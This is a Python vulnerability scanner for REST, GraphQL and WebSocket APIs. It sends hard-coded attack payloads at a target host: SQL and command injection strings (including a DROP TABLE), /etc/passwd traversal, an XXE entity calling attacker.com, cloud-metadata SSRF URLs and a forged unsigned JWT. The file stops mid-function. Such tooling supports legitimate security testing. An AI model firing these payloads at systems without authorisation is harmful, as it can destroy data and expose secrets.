#!/usr/bin/env python3
"""
Mobile and API Security Testing Engine
Comprehensive mobile app testing, API security testing, GraphQL, WebSocket assessment
"""

import asyncio
import aiohttp
import json
import base64
import hashlib
import hmac
import jwt
import time
import random
import string
import re
import xml.etree.ElementTree as ET
from typing import Dict, List, Set, Tuple, Optional, Any
import logging
from datetime import datetime, timedelta
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
import subprocess
import tempfile
import os
from pathlib import Path

# Mobile testing imports
try:
    import frida
    FRIDA_AVAILABLE = True
except ImportError:
    FRIDA_AVAILABLE = False

try:
    from androguard.core.bytecodes import apk
    from androguard.core.bytecodes import dvm
    from androguard.core.analysis import analysis
    ANDROGUARD_AVAILABLE = True
except ImportError:
    ANDROGUARD_AVAILABLE = False

# WebSocket testing
try:
    import websockets
    WEBSOCKETS_AVAILABLE = True
except ImportError:
    WEBSOCKETS_AVAILABLE = False

# GraphQL testing
try:
    import graphql
    from graphql import build_schema, validate, parse
    GRAPHQL_AVAILABLE = True
except ImportError:
    GRAPHQL_AVAILABLE = False

class MobileAPISecurityEngine:
    def __init__(self, target: str, config: Dict = None):
        self.target = target
        self.config = config or {}
        self.results = {
            'api_vulnerabilities': [],
            'mobile_vulnerabilities': [],
            'graphql_vulnerabilities': [],
            'websocket_vulnerabilities': [],
            'authentication_issues': [],
            'authorization_issues': [],
            'data_exposure_issues': [],
            'business_logic_issues': [],
            'configuration_issues': []
        }
        
        self.session = None
        self.logger = logging.getLogger(__name__)
        
        # API testing configurations
        self.api_endpoints = []
        self.api_schemas = {}
        self.authentication_tokens = {}
        
        # Mobile testing configurations
        self.mobile_apps = []
        self.frida_scripts = {}
        
        # GraphQL configurations
        self.graphql_endpoints = []
        self.graphql_schemas = {}
        
        # WebSocket configurations
        self.websocket_endpoints = []
        
        # Common payloads and test cases
        self.test_payloads = self._load_test_payloads()
        self.api_test_cases = self._load_api_test_cases()
        
    async def __aenter__(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=30),
            headers={
                'User-Agent': 'Mobile-API-Security-Scanner/1.0',
                'Accept': 'application/json, application/xml, text/plain, */*',
                'Content-Type': 'application/json'
            }
        )
        return self
        
    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()

    def _load_test_payloads(self) -> Dict:
        """Load test payloads for various attack types"""
        return {
            'sql_injection': [
                "' OR 1=1--",
                "' UNION SELECT 1,2,3--",
                "'; DROP TABLE users--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"
            ],
            'nosql_injection': [
                '{"$ne": null}',
                '{"$regex": ".*"}',
                '{"$where": "1==1"}',
                '{"$gt": ""}'
            ],
            'xss': [
                '<script>alert("XSS")</script>',
                '<img src=x onerror=alert("XSS")>',
                'javascript:alert("XSS")',
                '<svg onload=alert("XSS")>'
            ],
            'command_injection': [
                '; ls -la',
                '| whoami',
                '`id`',
                '$(uname -a)'
            ],
            'path_traversal': [
                '../../../etc/passwd',
                '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
                '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
                '....//....//....//etc/passwd'
            ],
            'xxe': [
                '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
                '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://attacker.com/evil.dtd">]><root>&test;</root>'
            ],
            'ssrf': [
                'http://localhost:22',
                'http://169.254.169.254/latest/meta-data/',
                'file:///etc/passwd',
                'gopher://localhost:25/_HELO%20localhost'
            ]
        }

    def _load_api_test_cases(self) -> Dict:
        """Load API-specific test cases"""
        return {
            'authentication': [
                'missing_token',
                'invalid_token',
                'expired_token',
                'weak_token',
                'token_manipulation'
            ],
            'authorization': [
                'horizontal_privilege_escalation',
                'vertical_privilege_escalation',
                'idor',
                'role_manipulation',
                'resource_access_bypass'
            ],
            'input_validation': [
                'parameter_pollution',
                'type_confusion',
                'boundary_testing',
                'format_string_bugs',
                'buffer_overflow'
            ],
            'business_logic': [
                'race_conditions',
                'workflow_bypass',
                'price_manipulation',
                'quantity_manipulation',
                'time_manipulation'
            ],
            'information_disclosure': [
                'error_messages',
                'debug_information',
                'stack_traces',
                'configuration_exposure',
                'sensitive_data_exposure'
            ]
        }

    async def comprehensive_mobile_api_testing(self) -> Dict:
        """Perform comprehensive mobile and API security testing"""
        self.logger.info(f"Starting comprehensive mobile and API security testing for {self.target}")
        
        # Discover APIs and endpoints
        await self.discover_apis()
        
        # Test API security
        await self.test_api_security()
        
        # Test GraphQL endpoints
        await self.test_graphql_security()
        
        # Test WebSocket endpoints
        await self.test_websocket_security()
        
        # Test mobile applications
        await self.test_mobile_security()
        
        # Test authentication and authorization
        await self.test_authentication_authorization()
        
        # Test for data exposure
        await self.test_data_exposure()
        
        # Test business logic
        await self.test_business_logic()
        
        # Test configurations
        await self.test_configurations()
        
        return self.results

    async def discover_apis(self):
        """Discover API endpoints and schemas"""
        self.logger.info("Discovering API endpoints")
        
        # Common API discovery paths
        discovery_paths = [
            '/api',
            '/api/v1',
            '/api/v2',
            '/rest',
            '/graphql',
            '/swagger',
            '/swagger.json',
            '/swagger.yaml',
            '/openapi.json',
            '/api-docs',
            '/docs',
            '/redoc',
            '/.well-known/openapi_configuration',
            '/v1/swagger.json',
            '/v2/swagger.json',
            '/api/swagger.json',
            '/api/docs',
            '/api/documentation'
        ]
        
        discovered_endpoints = []
        
        for path in discovery_paths:
            try:
                url = urljoin(f"https://{self.target}", path)
                async with self.session.get(url) as response:
                    if response.status == 200:
                        content_type = response.headers.get('content-type', '').lower()
                        content = await response.text()
                        
                        discovered_endpoints.append({
                            'url': url,
                            'status': response.status,
                            'content_type': content_type,
                            'content_length': len(content),
                            'type': self._identify_api_type(path, content_type, content)
                        })
                        
                        # Parse API documentation
                        if 'swagger' in path or 'openapi' in path:
                            await self._parse_openapi_spec(url, content)
                        elif 'graphql' in path:
                            await self._discover_graphql_schema(url)
                            
            except Exception as e:
                self.logger.debug(f"Error accessing {path}: {e}")
        
        self.api_endpoints = discovered_endpoints
        self.logger.info(f"Discovered {len(discovered_endpoints)} API endpoints")

    def _identify_api_type(self, path: str, content_type: str, content: str) -> str:
        """Identify the type of API endpoint"""
        if 'graphql' in path.lower():
            return 'graphql'
        elif 'swagger' in path.lower() or 'openapi' in path.lower():
            return 'openapi_spec'
        elif 'application/json' in content_type:
            return 'rest_api'
        elif 'application/xml' in content_type:
            return 'soap_api'
        elif 'text/html' in content_type and 'api' in content.lower():
            return 'api_documentation'
        else:
            return 'unknown'

    async def _parse_openapi_spec(self, url: str, content: str):
        """Parse OpenAPI/Swagger specification"""
        try:
            if content.strip().startswith('{'):
                # JSON format
                spec = json.loads(content)
            else:
                # YAML format (simplified parsing)
                import yaml
                spec = yaml.safe_load(content)
            
            # Extract endpoints from spec
            if 'paths' in spec:
                base_url = f"https://{self.target}"
                if 'servers' in spec and spec['servers']:
                    base_url = spec['servers'][0].get('url', base_url)
                
                for path, methods in spec['paths'].items():
                    for method, details in methods.items():
                        if method.upper() in ['GET', 'POST', 'PUT', 'DELETE', 'PATCH']:
                            endpoint_url = urljoin(base_url, path)
                            
                            self.api_endpoints.append({
                                'url': endpoint_url,
                                'method': method.upper(),
                                'path': path,
                                'parameters': details.get('parameters', []),
                                'requestBody': details.get('requestBody', {}),
                                'responses': details.get('responses', {}),
                                'security': details.get('security', []),
                                'type': 'openapi_endpoint'
                            })
            
            self.api_schemas[url] = spec
            
        except Exception as e:
            self.logger.debug(f"Error parsing OpenAPI spec from {url}: {e}")

    async def _discover_graphql_schema(self, url: str):
        """Discover GraphQL schema through introspection"""
        introspection_query = """
        query IntrospectionQuery {
            __schema {
                queryType { name }
                mutationType { name }
                subscriptionType { name }
                types {
                    ...FullType
                }
            }
        }
        
        fragment FullType on __Type {
            kind
            name
            description
            fields(includeDeprecated: true) {
                name
                description
                args {
                    ...InputValue
                }
                type {
                    ...TypeRef
                }
                isDeprecated
                deprecationReason
            }
            inputFields {
                ...InputValue
            }
            interfaces {
                ...TypeRef
            }
            enumValues(includeDeprecated: true) {
                name
                description
                isDeprecated
                deprecationReason
            }
            possibleTypes {
                ...TypeRef
            }
        }
        
        fragment InputValue on __InputValue {
            name
            description
            type { ...TypeRef }
            defaultValue
        }
        
        fragment TypeRef on __Type {
            kind
            name
            ofType {
                kind
                name
                ofType {
                    kind
                    name
                    ofType {
                        kind
                        name
                        ofType {
                            kind
                            name
                            ofType {
                                kind
                                name
                                ofType {
                                    kind
                                    name
                                    ofType {
                                        kind
                                        name
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
        """
        
        try:
            payload = {'query': introspection_query}
            async with self.session.post(url, json=payload) as response:
                if response.status == 200:
                    schema_data = await response.json()
                    if 'data' in schema_data and '__schema' in schema_data['data']:
                        self.graphql_schemas[url] = schema_data['data']['__schema']
                        self.graphql_endpoints.append(url)
                        
        except Exception as e:
            self.logger.debug(f"Error discovering GraphQL schema at {url}: {e}")

    async def test_api_security(self):
        """Test API security vulnerabilities"""
        self.logger.info("Testing API security")
        
        for endpoint in self.api_endpoints:
            if endpoint.get('type') == 'openapi_endpoint':
                await self._test_openapi_endpoint(endpoint)
            else:
                await self._test_generic_api_endpoint(endpoint)

    async def _test_openapi_endpoint(self, endpoint: Dict):
        """Test OpenAPI endpoint for vulnerabilities"""
        url = endpoint['url']
        method = endpoint.get('method', 'GET')
        
        # Test authentication bypass
        await self._test_authentication_bypass(url, method)
        
        # Test authorization bypass
        await self._test_authorization_bypass(url, method)
        
        # Test input validation
        await self._test_input_validation(url, method, endpoint)
        
        # Test injection vulnerabilities
        await self._test_injection_vulnerabilities(url, method, endpoint)
        
        # Test business logic
        await self._test_business_logic_api(url, method, endpoint)

    async def _test_generic_api_endpoint(self, endpoint: Dict):
        """Test generic API endpoint"""
        url = endpoint['url']
        
        # Test common HTTP methods
        methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS']
        
        for method in methods:
            try:
                async with self.session.request(method, url) as response:
                    # Check for method-specific vulnerabilities
                    await self._analyze_api_response(url, method, response)
                    
            except Exception as e:
                self.logger.debug(f"Error testing {method} {url}: {e}")

    async def _test_authentication_bypass(self, url: str, method: str):
        """Test authentication bypass vulnerabilities"""
        test_cases = [
            # No authentication
            {},
            # Invalid tokens
            {'Authorization': 'Bearer invalid_token'},
            {'Authorization': 'Bearer '},
            {'X-API-Key': 'invalid_key'},
            # Token manipulation
            {'Authorization': 'Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.'},
            # Header manipulation
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Real-IP': '127.0.0.1'},
            {'X-Originating-IP': '127.0.0.1'}
        ]
        
        for headers in test_cases:
            try:
                async with self.session.request(method, url, headers=headers) as response:
                    if response.status == 200:
                        content = await response.text()
                        
                        # Check if sensitive data is exposed
                        if self._contains_sensitive_data(content):
                            self.results['authentication_issues'].append({
                                'type': 'authentication_bypass',
                                'url': url,
                                'method': method,
                                'headers': headers,
                                'status': response.status,
                                'description': 'Authentication bypass detected',
                                'severity': 'High'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing authentication bypass: {e}")

    async def _test_authorization_bypass(self, url: str, method: str):
        """Test authorization bypass vulnerabilities"""
        # Test with different user contexts
        user_tokens = [
            'user_token_1',
            'user_token_2',
            'admin_token',
            'guest_token'
        ]
        
        # Test IDOR by manipulating IDs in URL
        if re.search(r'/\d+', url):
            # Test different user IDs
            test_ids = ['1', '2', '999', '0', '-1', 'admin', 'test']
            
            for test_id in test_ids:
                test_url = re.sub(r'/\d+', f'/{test_id}', url)
                
                try:
                    async with self.session.request(method, test_url) as response:
                        if response.status == 200:
                            content = await response.text()
                            
                            if self._contains_user_data(content):
                                self.results['authorization_issues'].append({
                                    'type': 'idor',
                                    'url': test_url,
                                    'method': method,
                                    'original_url': url,
                                    'test_id': test_id,
                                    'status': response.status,
                                    'description': f'IDOR vulnerability - accessed data with ID {test_id}',
                                    'severity': 'High'
                                })
                                
                except Exception as e:
                    self.logger.debug(f"Error testing IDOR: {e}")

    async def _test_input_validation(self, url: str, method: str, endpoint: Dict):
        """Test input validation vulnerabilities"""
        parameters = endpoint.get('parameters', [])
        
        for param in parameters:
            param_name = param.get('name')
            param_type = param.get('schema', {}).get('type', 'string')
            param_location = param.get('in', 'query')
            
            # Test different payload types
            for payload_type, payloads in self.test_payloads.items():
                for payload in payloads:
                    await self._test_parameter_injection(
                        url, method, param_name, payload, param_location, payload_type
                    )

    async def _test_parameter_injection(self, url: str, method: str, param_name: str, 
                                      payload: str, location: str, payload_type: str):
        """Test parameter injection"""
        try:
            if location == 'query':
                # URL parameter
                test_url = f"{url}?{param_name}={payload}"
                async with self.session.request(method, test_url) as response:
                    await self._analyze_injection_response(
                        test_url, method, response, payload_type, param_name, payload
                    )
                    
            elif location == 'header':
                # Header parameter
                headers = {param_name: payload}
                async with self.session.request(method, url, headers=headers) as response:
                    await self._analyze_injection_response(
                        url, method, response, payload_type, param_name, payload
                    )
                    
            elif location == 'body':
                # Body parameter
                if method in ['POST', 'PUT', 'PATCH']:
                    data = {param_name: payload}
                    async with self.session.request(method, url, json=data) as response:
                        await self._analyze_injection_response(
                            url, method, response, payload_type, param_name, payload
                        )
                        
        except Exception as e:
            self.logger.debug(f"Error testing parameter injection: {e}")

    async def _analyze_injection_response(self, url: str, method: str, response, 
                                        payload_type: str, param_name: str, payload: str):
        """Analyze response for injection vulnerabilities"""
        content = await response.text()
        
        # SQL injection indicators
        if payload_type == 'sql_injection':
            sql_errors = [
                'mysql_fetch_array', 'mysql_num_rows', 'mysql_error',
                'postgresql', 'pg_query', 'ora-', 'sqlite_',
                'syntax error', 'sql syntax', 'database error'
            ]
            
            if any(error in content.lower() for error in sql_errors):
                self.results['api_vulnerabilities'].append({
                    'type': 'sql_injection',
                    'url': url,
                    'method': method,
                    'parameter': param_name,
                    'payload': payload,
                    'status': response.status,
                    'description': 'SQL injection vulnerability detected',
                    'severity': 'Critical'
                })
        
        # XSS indicators
        elif payload_type == 'xss':
            if payload in content:
                self.results['api_vulnerabilities'].append({
                    'type': 'xss',
                    'url': url,
                    'method': method,
                    'parameter': param_name,
                    'payload': payload,
                    'status': response.status,
                    'description': 'XSS vulnerability detected',
                    'severity': 'High'
                })
        
        # Command injection indicators
        elif payload_type == 'command_injection':
            cmd_indicators = ['uid=', 'gid=', 'root:', 'bin/sh', 'cmd.exe']
            
            if any(indicator in content for indicator in cmd_indicators):
                self.results['api_vulnerabilities'].append({
                    'type': 'command_injection',
                    'url': url,
                    'method': method,
                    'parameter': param_name,
                    'payload': payload,
                    'status': response.status,
                    'description': 'Command injection vulnerability detected',
                    'severity': 'Critical'
                })

    async def _test_injection_vulnerabilities(self, url: str, method: str, endpoint: Dict):
        """Test various injection vulnerabilities"""
        # Test JSON injection
        if method in ['POST', 'PUT', 'PATCH']:
            json_payloads = [
                {'test': '{"$ne": null}'},  # NoSQL injection
                {'test': '<script>alert("XSS")</script>'},  # XSS
                {'test': "'; DROP TABLE users--"},  # SQL injection
            ]
            
            for payload in json_payloads:
                try:
                    async with self.session.request(method, url, json=payload) as response:
                        content = await response.text()
                        
                        # Analyze response for vulnerabilities
                        if 'error' in content.lower() and 'sql' in content.lower():
                            self.results['api_vulnerabilities'].append({
                                'type': 'json_injection',
                                'url': url,
                                'method': method,
                                'payload': payload,
                                'status': response.status,
                                'description': 'JSON injection vulnerability detected',
                                'severity': 'High'
                            })
                            
                except Exception as e:
                    self.logger.debug(f"Error testing JSON injection: {e}")

    async def _test_business_logic_api(self, url: str, method: str, endpoint: Dict):
        """Test business logic vulnerabilities in APIs"""
        # Test rate limiting
        await self._test_rate_limiting(url, method)
        
        # Test parameter manipulation
        await self._test_parameter_manipulation(url, method)
        
        # Test workflow bypass
        await self._test_workflow_bypass(url, method)

    async def _test_rate_limiting(self, url: str, method: str):
        """Test rate limiting implementation"""
        request_count = 0
        rate_limited = False
        
        # Send multiple requests quickly
        for i in range(20):
            try:
                start_time = time.time()
                async with self.session.request(method, url) as response:
                    end_time = time.time()
                    request_count += 1
                    
                    if response.status == 429:  # Too Many Requests
                        rate_limited = True
                        break
                    elif response.status == 200:
                        # Check response time (might indicate rate limiting)
                        if end_time - start_time > 5:  # Slow response
                            break
                            
            except Exception as e:
                self.logger.debug(f"Error testing rate limiting: {e}")
                break
        
        if not rate_limited and request_count >= 15:
            self.results['business_logic_issues'].append({
                'type': 'missing_rate_limiting',
                'url': url,
                'method': method,
                'requests_sent': request_count,
                'description': 'No rate limiting detected',
                'severity': 'Medium'
            })

    async def _test_parameter_manipulation(self, url: str, method: str):
        """Test parameter manipulation vulnerabilities"""
        # Test negative values
        if '?' in url:
            base_url, params = url.split('?', 1)
            param_pairs = params.split('&')
            
            for param_pair in param_pairs:
                if '=' in param_pair:
                    param_name, param_value = param_pair.split('=', 1)
                    
                    # Test negative values
                    if param_value.isdigit():
                        test_values = ['-1', '0', '999999', '-999999']
                        
                        for test_value in test_values:
                            test_url = url.replace(f'{param_name}={param_value}', f'{param_name}={test_value}')
                            
                            try:
                                async with self.session.request(method, test_url) as response:
                                    if response.status == 200:
                                        content = await response.text()
                                        
                                        # Check for unexpected behavior
                                        if 'error' not in content.lower() and len(content) > 100:
                                            self.results['business_logic_issues'].append({
                                                'type': 'parameter_manipulation',
                                                'url': test_url,
                                                'method': method,
                                                'parameter': param_name,
                                                'test_value': test_value,
                                                'original_value': param_value,
                                                'description': f'Parameter manipulation successful with value {test_value}',
                                                'severity': 'Medium'
                                            })
                                            
                            except Exception as e:
                                self.logger.debug(f"Error testing parameter manipulation: {e}")

    async def _test_workflow_bypass(self, url: str, method: str):
        """Test workflow bypass vulnerabilities"""
        # Test direct access to protected endpoints
        protected_patterns = [
            '/admin/', '/dashboard/', '/profile/', '/settings/',
            '/payment/', '/checkout/', '/confirm/', '/complete/'
        ]
        
        for pattern in protected_patterns:
            if pattern in url.lower():
                # Try accessing without proper authentication/authorization
                try:
                    async with self.session.request(method, url) as response:
                        if response.status == 200:
                            content = await response.text()
                            
                            if self._contains_sensitive_data(content):
                                self.results['business_logic_issues'].append({
                                    'type': 'workflow_bypass',
                                    'url': url,
                                    'method': method,
                                    'pattern': pattern,
                                    'description': f'Direct access to protected endpoint {pattern}',
                                    'severity': 'High'
                                })
                                
                except Exception as e:
                    self.logger.debug(f"Error testing workflow bypass: {e}")

    async def test_graphql_security(self):
        """Test GraphQL security vulnerabilities"""
        self.logger.info("Testing GraphQL security")
        
        for endpoint in self.graphql_endpoints:
            await self._test_graphql_endpoint(endpoint)

    async def _test_graphql_endpoint(self, endpoint: str):
        """Test GraphQL endpoint for vulnerabilities"""
        # Test introspection
        await self._test_graphql_introspection(endpoint)
        
        # Test query depth limiting
        await self._test_graphql_depth_limiting(endpoint)
        
        # Test query complexity limiting
        await self._test_graphql_complexity_limiting(endpoint)
        
        # Test injection vulnerabilities
        await self._test_graphql_injection(endpoint)
        
        # Test authorization bypass
        await self._test_graphql_authorization(endpoint)

    async def _test_graphql_introspection(self, endpoint: str):
        """Test GraphQL introspection vulnerability"""
        introspection_query = """
        query {
            __schema {
                types {
                    name
                    fields {
                        name
                        type {
                            name
                        }
                    }
                }
            }
        }
        """
        
        try:
            payload = {'query': introspection_query}
            async with self.session.post(endpoint, json=payload) as response:
                if response.status == 200:
                    result = await response.json()
                    
                    if 'data' in result and '__schema' in result['data']:
                        self.results['graphql_vulnerabilities'].append({
                            'type': 'introspection_enabled',
                            'url': endpoint,
                            'description': 'GraphQL introspection is enabled',
                            'severity': 'Medium',
                            'schema_info': result['data']['__schema']
                        })
                        
        except Exception as e:
            self.logger.debug(f"Error testing GraphQL introspection: {e}")

    async def _test_graphql_depth_limiting(self, endpoint: str):
        """Test GraphQL query depth limiting"""
        # Create deeply nested query
        deep_query = "query { "
        for i in range(20):  # 20 levels deep
            deep_query += "user { "
        deep_query += "id"
        deep_query += " }" * 20
        deep_query += " }"
        
        try:
            payload = {'query': deep_query}
            async with self.session.post(endpoint, json=payload) as response:
                result = await response.json()
                
                if response.status == 200 and 'data' in result:
                    self.results['graphql_vulnerabilities'].append({
                        'type': 'no_depth_limiting',
                        'url': endpoint,
                        'query': deep_query,
                        'description': 'GraphQL query depth limiting not implemented',
                        'severity': 'Medium'
                    })
                    
        except Exception as e:
            self.logger.debug(f"Error testing GraphQL depth limiting: {e}")

    async def _test_graphql_complexity_limiting(self, endpoint: str):
        """Test GraphQL query complexity limiting"""
        # Create complex query with multiple fields
        complex_query = """
        query {
            users {
                id
                name
                email
                posts {
                    id
                    title
                    content
                    comments {
                        id
                        content
                        author {
                            id
                            name
                            email
                        }
                    }
                }
                followers {
                    id
                    name
                    email
                }
                following {
                    id
                    name
                    email
                }
            }
        }
        """
        
        try:
            payload = {'query': complex_query}
            async with self.session.post(endpoint, json=payload) as response:
                result = await response.json()
                
                if response.status == 200 and 'data' in result:
                    self.results['graphql_vulnerabilities'].append({
                        'type': 'no_complexity_limiting',
                        'url': endpoint,
                        'query': complex_query,
                        'description': 'GraphQL query complexity limiting not implemented',
                        'severity': 'Medium'
                    })
                    
        except Exception as e:
            self.logger.debug(f"Error testing GraphQL complexity limiting: {e}")

    async def _test_graphql_injection(self, endpoint: str):
        """Test GraphQL injection vulnerabilities"""
        injection_payloads = [
            '"; DROP TABLE users--',
            "'; SELECT * FROM users--",
            '<script>alert("XSS")</script>',
            '${7*7}',
            '#{7*7}'
        ]
        
        for payload in injection_payloads:
            query = f'''
            query {{
                user(id: "{payload}") {{
                    id
                    name
                }}
            }}
            '''
            
            try:
                request_payload = {'query': query}
                async with self.session.post(endpoint, json=request_payload) as response:
                    result = await response.json()
                    
                    if 'errors' in result:
                        error_message = str(result['errors'])
                        
                        # Check for SQL injection indicators
                        if any(indicator in error_message.lower() for indicator in ['sql', 'mysql', 'postgresql']):
                            self.results['graphql_vulnerabilities'].append({
                                'type': 'sql_injection',
                                'url': endpoint,
                                'payload': payload,
                                'query': query,
                                'error': error_message,
                                'description': 'GraphQL SQL injection vulnerability detected',
                                'severity': 'Critical'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing GraphQL injection: {e}")

    async def _test_graphql_authorization(self, endpoint: str):
        """Test GraphQL authorization bypass"""
        # Test accessing sensitive fields without authorization
        sensitive_queries = [
            'query { users { id name email password } }',
            'query { admin { id name permissions } }',
            'query { secrets { key value } }',
            'mutation { deleteUser(id: "1") { success } }'
        ]
        
        for query in sensitive_queries:
            try:
                payload = {'query': query}
                async with self.session.post(endpoint, json=payload) as response:
                    result = await response.json()
                    
                    if response.status == 200 and 'data' in result:
                        # Check if sensitive data is returned
                        data_str = json.dumps(result['data'])
                        if any(field in data_str.lower() for field in ['password', 'secret', 'token', 'key']):
                            self.results['graphql_vulnerabilities'].append({
                                'type': 'authorization_bypass',
                                'url': endpoint,
                                'query': query,
                                'data': result['data'],
                                'description': 'GraphQL authorization bypass - sensitive data accessible',
                                'severity': 'High'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing GraphQL authorization: {e}")

    async def test_websocket_security(self):
        """Test WebSocket security vulnerabilities"""
        self.logger.info("Testing WebSocket security")
        
        if not WEBSOCKETS_AVAILABLE:
            self.logger.warning("WebSockets library not available")
            return
        
        # Discover WebSocket endpoints
        await self._discover_websocket_endpoints()
        
        # Test each WebSocket endpoint
        for endpoint in self.websocket_endpoints:
            await self._test_websocket_endpoint(endpoint)

    async def _discover_websocket_endpoints(self):
        """Discover WebSocket endpoints"""
        # Common WebSocket paths
        ws_paths = [
            '/ws',
            '/websocket',
            '/socket.io',
            '/chat',
            '/live',
            '/stream',
            '/notifications',
            '/updates'
        ]
        
        for path in ws_paths:
            ws_url = f"ws://{self.target}{path}"
            wss_url = f"wss://{self.target}{path}"
            
            for url in [ws_url, wss_url]:
                try:
                    async with websockets.connect(url, timeout=5) as websocket:
                        self.websocket_endpoints.append(url)
                        await websocket.close()
                        
                except Exception as e:
                    self.logger.debug(f"WebSocket connection failed for {url}: {e}")

    async def _test_websocket_endpoint(self, endpoint: str):
        """Test WebSocket endpoint for vulnerabilities"""
        try:
            async with websockets.connect(endpoint, timeout=10) as websocket:
                # Test authentication bypass
                await self._test_websocket_auth_bypass(websocket, endpoint)
                
                # Test injection vulnerabilities
                await self._test_websocket_injection(websocket, endpoint)
                
                # Test message manipulation
                await self._test_websocket_message_manipulation(websocket, endpoint)
                
        except Exception as e:
            self.logger.debug(f"Error testing WebSocket endpoint {endpoint}: {e}")

    async def _test_websocket_auth_bypass(self, websocket, endpoint: str):
        """Test WebSocket authentication bypass"""
        # Try sending messages without authentication
        test_messages = [
            '{"type": "auth", "token": "invalid"}',
            '{"type": "admin", "command": "list_users"}',
            '{"type": "message", "content": "test"}',
            '{"action": "get_sensitive_data"}'
        ]
        
        for message in test_messages:
            try:
                await websocket.send(message)
                response = await asyncio.wait_for(websocket.recv(), timeout=5)
                
                # Check if sensitive data is returned without proper auth
                if self._contains_sensitive_data(response):
                    self.results['websocket_vulnerabilities'].append({
                        'type': 'authentication_bypass',
                        'url': endpoint,
                        'message': message,
                        'response': response,
                        'description': 'WebSocket authentication bypass detected',
                        'severity': 'High'
                    })
                    
            except asyncio.TimeoutError:
                pass
            except Exception as e:
                self.logger.debug(f"Error testing WebSocket auth bypass: {e}")

    async def _test_websocket_injection(self, websocket, endpoint: str):
        """Test WebSocket injection vulnerabilities"""
        injection_payloads = [
            '{"message": "<script>alert(\\"XSS\\")</script>"}',
            '{"query": "\\"; DROP TABLE users--"}',
            '{"command": "; ls -la"}',
            '{"data": "{{7*7}}"}'
        ]
        
        for payload in injection_payloads:
            try:
                await websocket.send(payload)
                response = await asyncio.wait_for(websocket.recv(), timeout=5)
                
                # Check for injection indicators
                if 'error' in response.lower() and ('sql' in response.lower() or 'syntax' in response.lower()):
                    self.results['websocket_vulnerabilities'].append({
                        'type': 'injection',
                        'url': endpoint,
                        'payload': payload,
                        'response': response,
                        'description': 'WebSocket injection vulnerability detected',
                        'severity': 'High'
                    })
                    
            except asyncio.TimeoutError:
                pass
            except Exception as e:
                self.logger.debug(f"Error testing WebSocket injection: {e}")

    async def _test_websocket_message_manipulation(self, websocket, endpoint: str):
        """Test WebSocket message manipulation"""
        # Test message replay
        try:
            # Send a legitimate message
            legitimate_message = '{"type": "ping"}'
            await websocket.send(legitimate_message)
            response1 = await asyncio.wait_for(websocket.recv(), timeout=5)
            
            # Replay the same message
            await websocket.send(legitimate_message)
            response2 = await asyncio.wait_for(websocket.recv(), timeout=5)
            
            # Check if replay is accepted
            if response1 == response2 and 'error' not in response2.lower():
                self.results['websocket_vulnerabilities'].append({
                    'type': 'message_replay',
                    'url': endpoint,
                    'message': legitimate_message,
                    'description': 'WebSocket message replay vulnerability detected',
                    'severity': 'Medium'
                })
                
        except Exception as e:
            self.logger.debug(f"Error testing WebSocket message manipulation: {e}")

    async def test_mobile_security(self):
        """Test mobile application security"""
        self.logger.info("Testing mobile security")
        
        # This would require actual mobile apps to test
        # For now, we'll test mobile-related API endpoints
        await self._test_mobile_api_endpoints()

    async def _test_mobile_api_endpoints(self):
        """Test mobile-specific API endpoints"""
        mobile_patterns = [
            '/mobile/',
            '/app/',
            '/api/mobile/',
            '/api/app/',
            '/m/',
            '/android/',
            '/ios/'
        ]
        
        for pattern in mobile_patterns:
            test_url = f"https://{self.target}{pattern}"
            
            try:
                async with self.session.get(test_url) as response:
                    if response.status == 200:
                        content = await response.text()
                        
                        # Check for mobile-specific vulnerabilities
                        if self._contains_mobile_vulnerabilities(content):
                            self.results['mobile_vulnerabilities'].append({
                                'type': 'mobile_api_exposure',
                                'url': test_url,
                                'description': 'Mobile API endpoint with potential vulnerabilities',
                                'severity': 'Medium'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing mobile API endpoint: {e}")

    async def test_authentication_authorization(self):
        """Test authentication and authorization mechanisms"""
        self.logger.info("Testing authentication and authorization")
        
        # Test JWT vulnerabilities
        await self._test_jwt_vulnerabilities()
        
        # Test OAuth vulnerabilities
        await self._test_oauth_vulnerabilities()
        
        # Test session management
        await self._test_session_management()

    async def _test_jwt_vulnerabilities(self):
        """Test JWT token vulnerabilities"""
        # Common JWT endpoints
        jwt_endpoints = [
            '/auth/login',
            '/api/auth/login',
            '/login',
            '/signin',
            '/authenticate'
        ]
        
        for endpoint in jwt_endpoints:
            url = f"https://{self.target}{endpoint}"
            
            try:
                # Try to get a JWT token
                login_data = {
                    'username': 'test@example.com',
                    'password': 'password123'
                }
                
                async with self.session.post(url, json=login_data) as response:
                    if response.status in [200, 201]:
                        result = await response.json()
                        
                        # Look for JWT tokens
                        token = None
                        if 'token' in result:
                            token = result['token']
                        elif 'access_token' in result:
                            token = result['access_token']
                        elif 'jwt' in result:
                            token = result['jwt']
                        
                        if token and token.count('.') == 2:  # JWT format
                            await self._analyze_jwt_token(token, url)
                            
            except Exception as e:
                self.logger.debug(f"Error testing JWT endpoint {url}: {e}")

    async def _analyze_jwt_token(self, token: str, source_url: str):
        """Analyze JWT token for vulnerabilities"""
        try:
            # Decode JWT without verification
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            vulnerabilities = []
            
            # Check for 'none' algorithm
            if header.get('alg') == 'none':
                vulnerabilities.append({
                    'type': 'jwt_none_algorithm',
                    'description': 'JWT uses "none" algorithm',
                    'severity': 'High'
                })
            
            # Check for weak algorithms
